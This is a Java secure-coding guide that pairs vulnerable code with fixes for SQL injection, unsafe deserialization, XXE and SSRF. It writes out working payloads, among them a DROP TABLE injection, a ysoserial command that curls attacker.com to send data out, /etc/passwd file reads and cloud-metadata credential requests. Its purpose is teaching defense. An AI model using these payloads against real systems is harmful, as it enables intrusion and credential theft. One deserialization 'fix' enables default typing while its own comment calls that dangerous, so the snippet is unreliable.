# Java Security Vulnerabilities

---

## Case 1: SQL Injection via String Concatenation

### Vulnerable Code

```java
public User getUser(String username) {
    Statement stmt = connection.createStatement();
    ResultSet rs = stmt.executeQuery(
        "SELECT * FROM users WHERE username = '" + username + "'");
    return mapUser(rs);
}
```

### Explanation

Direct string concatenation inserts unsanitized user input directly into the SQL query syntax tree. An attacker can inject SQL fragments that alter the query's logic. The input `admin' OR '1'='1` produces:

```sql
SELECT * FROM users WHERE username = 'admin' OR '1'='1'
```

This returns every row in the `users` table because `'1'='1'` is always true, bypassing authentication entirely.

### Exploitation

```
GET /api/user?username=admin'--
```

The `--` comments out the rest of the query. If the backend executes:

```sql
SELECT * FROM users WHERE username = 'admin'--'
```

the trailing `'` is ignored, and the query returns the admin user's row without requiring a valid password. More damaging payloads include `'; DROP TABLE users;--` for data destruction or `' UNION SELECT ...` for data exfiltration.

### Fixed Code

```java
public User getUser(String username) {
    PreparedStatement pstmt = connection.prepareStatement(
        "SELECT * FROM users WHERE username = ?");
    pstmt.setString(1, username);
    ResultSet rs = pstmt.executeQuery();
    return mapUser(rs);
}
```

Parameterized queries separate SQL code from data. The driver escapes the `username` value safely, so `admin' OR '1'='1` is treated as a literal string, never as SQL syntax.

---

## Case 2: Unsafe Deserialization

### Vulnerable Code

```java
public Object deserialize(byte[] data) {
    ObjectInputStream ois = new ObjectInputStream(new ByteArrayInputStream(data));
    return ois.readObject(); // RCE if data contains gadget chain
}
```

### Explanation

`ObjectInputStream.readObject()` deserializes arbitrary classes present on the classpath. Attackers craft payloads containing "gadget chains" — sequences of method calls from common libraries (commons-collections, commons-beanutils, Spring, etc.) that ultimately invoke `Runtime.exec()` or similar. This produces Remote Code Execution (RCE) with zero authentication.

### Exploitation

The [ysoserial](https://github.com/frohoff/ysoserial) tool generates payloads for known gadget chains:

```bash
java -jar ysoserial.jar CommonsCollections1 'curl attacker.com/$(whoami)' | base64
```

The base64-encoded blob is sent to the application's deserialization endpoint. Upon deserialization, the gadget chain executes the curl command, exfiltrating the server's username to an attacker-controlled host.

### Fixed Code

```java
public Object deserialize(byte[] data) {
    WhitelistObjectInputStream ois = new WhitelistObjectInputStream(data);
    ois.addAllowedClass(User.class);
    ois.addAllowedClass(Address.class);
    return ois.readObject();
}
```

A whitelist-based `ObjectInputStream` override rejects any class not in the allowed set. Even better, avoid Java serialization entirely:

```java
public User deserializeUser(String json) {
    ObjectMapper mapper = new ObjectMapper();
    mapper.enableDefaultTyping(); // still dangerous — use @JsonTypeInfo with allowlist instead
    return mapper.readValue(json, User.class);
}
```

Prefer JSON or Protocol Buffers — they only produce data, never arbitrary object graphs.

---

## Case 3: XXE (XML External Entity) Injection

### Vulnerable Code

```java
DocumentBuilder db = DocumentBuilderFactory.newInstance().newDocumentBuilder();
Document doc = db.parse(new InputSource(new StringReader(xml)));
```

### Explanation

Default `DocumentBuilderFactory` configuration enables DOCTYPE declarations and external entity resolution. An attacker can define an entity that reads local files, makes HTTP requests (SSRF), or causes denial of service via the "billion laughs" entity expansion attack.

### Exploitation

**File disclosure payload:**

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>&xxe;</root>
```

The parser replaces `&xxe;` with the contents of `/etc/passwd`, which is returned in the response.

**SSRF payload:**

```xml
<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">
```

On cloud providers, this reads instance metadata, potentially exposing IAM credentials.

**Billion laughs (DoS):**

```xml
<!ENTITY lol "lol">
<!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
<!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
...
<root>&lol999;</root>
```

### Fixed Code

```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
dbf.setFeature("http://xml.org/sax/features/external-general-entities", false);
dbf.setFeature("http://xml.org/sax/features/external-parameter-entities", false);
dbf.setXIncludeAware(false);
dbf.setExpandEntityReferences(false);
DocumentBuilder db = dbf.newDocumentBuilder();
```

Disabling DOCTYPE declarations entirely is the safest approach. If DTDs are required for legacy reasons, at minimum disable external entity resolution.

---

## Case 4: SSRF via URL.openConnection()

### Vulnerable Code

```java
public String fetchUrl(String url) throws IOException {
    URL u = new URL(url);
    HttpURLConnection conn = (HttpURLConnection) u.openConnection();
    return new String(conn.getInputStream().readAllBytes());
}
```

### Explanation

`URL.openConnection()` follows the URL supplied by the user without validation. An attacker can target internal services (cloud metadata endpoints, internal dashboards, Redis, Elasticsearch) that are not exposed to the public internet but are reachable from the application server.

### Exploitation

```
GET /api/proxy?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/admin
```

On AWS, this returns temporary IAM credentials. Other targets:

| Target | URL |
|---|---|
| AWS metadata | `http://169.254.169.254/latest/meta-data/` |
| GCP metadata | `http://metadata.google.internal/computeMetadata/v1/` |
| Internal Redis | `http://10.0.0.6:6379/` |
| Internal DB | `http://10.0.0.7:5432/` |
| Kubernetes API | `https://kubernetes.default.svc/` |
| Local file (file://) | `file:///etc/passwd` |

### Fixed Code

```java
private static final Set<String> ALLOWED_HOSTS = Set.of("api.example.com", "cdn.example.com");

public String fetchUrl(String url) throws IOException {
    URL u = new URL(url);

    if (!ALLOWED_HOSTS.contains(u.getHost())) {
        throw new SecurityException("Host not allowed: " + u.getHost());
    }

    if (!"https".equalsIgnoreCase(u.getProtocol())) {
        throw new SecurityException("Only HTTPS allowed");
    }

    InetAddress addr = InetAddress.getByName(u.getHost());
    if (addr.isSiteLocalAddress() || addr.isLoopbackAddress() || addr.isLinkLocalAddress()) {
        throw new SecurityException("Private IP range not allowed");
    }

    HttpURLConnection conn = (HttpURLConnection) u.openConnection();
    conn.setConnectTimeout(5000);
    conn.setReadTimeout(5000);
    return new String(conn.getInputStream().readAllBytes());
}
```

A robust fix combines host allowlisting, protocol restriction (HTTPS only), and private IP range blocking using `InetAddress` checks.
